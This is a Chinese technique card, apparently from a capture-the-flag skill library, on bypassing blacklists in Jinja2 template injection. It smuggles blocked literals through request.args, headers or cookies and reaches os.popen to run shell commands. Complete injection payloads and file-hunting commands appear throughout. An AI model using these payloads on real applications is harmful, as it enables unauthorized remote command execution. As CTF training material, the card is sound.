---
id: ssti-request-args-literal-exfil-attr-getitem
name: SSTI 黑名单只扫注入参数时：用 request.args 外带字面量 + attr(__getitem__) 取字典键
description: 注入参数被下划线/引号/关键字黑名单拦死时，把危险字面量放进同请求的其他 query 参数，模板里只留 request.args.x 占位；老版 Jinja2 的 attr 不回退 getitem，字典取键须显式 |attr(__getitem__)。
tags: [web, harvested]
stage: search
domain: [web]
phase: expert
source: harvested
imported_at: 2026-12-02
---

# SSTI 黑名单只扫注入参数时：用 request.args 外带字面量 + attr(__getitem__) 取字典键

## 触发信号
- 已确认 Jinja2 SSTI（`{{7*7}}`→49、`{{7*"7"}}`→7777777），但注入参数（如 `?search=`）里只要出现 `_`、`'`、`"`、`__class__`、`popen`、`os`、`read` 等就 500 或空回显。
- 关键判别：**「每段单独测都通、拼起来 500」** —— 说明某个字面量进了黑名单，而不是语法错。
- 相邻字符串字面量拼接（`'__glo''bals__'`）也失败时（引号本身被 ban，拼接无从下手），走本卡路线。

## 步骤
1. **先确认黑名单的作用域**：黑名单通常只对**被注入的那个参数值**做子串匹配，同请求的其他 query 参数原样放行。验证方式：`?search={{7*7}}&a=__globals__` 若仍回显 49，说明 `a` 未被扫。
2. **把模板里所有危险字面量换成 `request.args.<短名>` 占位**，`search` 值内只留属性名/过滤器名（`lipsum`、`attr`、`request`、`args` 这些不含下划线的标识符）：
   ```
   {{(lipsum|attr(request.args.a)|attr(request.args.g))(request.args.o)|attr(request.args.p)(request.args.b)|attr(request.args.r)()}}
   ```
   配套参数：`a=__globals__&g=__getitem__&o=os&p=popen&r=read&b=<shell command>`
3. **老版 Jinja2 的 `attr` 只做 `getattr`、不回退 `getitem`**：`lipsum|attr('__globals__')` 拿到的是 `jinja2.utils` 的 globals **字典**，对字典取键必须显式再走一次 `|attr('__getitem__')` 并调用，即 `(lipsum|attr(a)|attr(g))(o)`。新版 Jinja2 会自动回退下标访问，所以这条链在新版上写 `|attr('__globals__')|attr('os')` 也能通 —— 老版不通，别误判为「链写错了」。
4. **语义**：`lipsum.__globals__['__getitem__']('os')` → `os` 模块 → `.popen(cmd).read()` 回显。
5. **发送前用 run_python 做字节级自检**（必做）：断言 `search` 值内不含 `_`、`'`、`"` 及所有被 ban 的关键字，再 `quote(safe="")` 编码。自检输出示例：`contains '_': False / contains 'popen': False / contains 'os': False`。
6. **取旗**：先 `b=ls -la <dir>` 定位怪名文件，再 `b=cat <path>`；兜底 `b=find / -iname '*flag*' 2>/dev/null`。别只信页面上静态列表里的花括号串（常是诱饵）。

## 证据
- `search` 值 130 字节，自检 `_`/`'`/`"`/`popen`/`os`/`read`/`globals`/`getitem` 全部 `False`，而完整 URL 仍能表达 `lipsum.__globals__['__getitem__']('os').popen(cmd).read()`。
- 题面实测：`{{_.ss}}`、含 `__class__` 或引号的 payload 均无回显/500；整条 payload 写 `popen` 也 500 → 关键字同在黑名单，故必须外带。

## 坑
- **别把外带载体写死成 `request.args`**：整个 query string 被 WAF 扫时，换 `request.values`（GET+POST 合并，参数可放 body）、`request.headers`（自定义头 `a:`/`g:`/`o:`）、`request.cookies`（`Cookie: a=...; g=...`）。四者语法一致，只换前缀。
- **`attr` 过滤器整体被禁时**改用原生下标：`{{lipsum[request.args.a][request.args.g](request.args.o)[request.args.p](request.args.b)[request.args.r]()}}` —— Jinja2 的 `[]` 原生回退 `getitem`，且 `[` `]` 通常不在黑名单。
- **`lipsum` 被禁时**换 `config`/`cycler`/`joiner`/`namespace` 作跳板，链形不变。
- **`{{ }}` 定界符被过滤时**用 `{%print ... %}` 语句块。
- **别在 `search` 里留任何下划线**：连 `request.args` 本身都安全（无下划线），但 `__globals__`、`__getitem__`、`__class__` 一个都不能留。
- **外带参数名要短且无下划线**（`a`/`g`/`o`/`p`/`r`/`b`），避免自己撞上黑名单或 URL 长度限制。
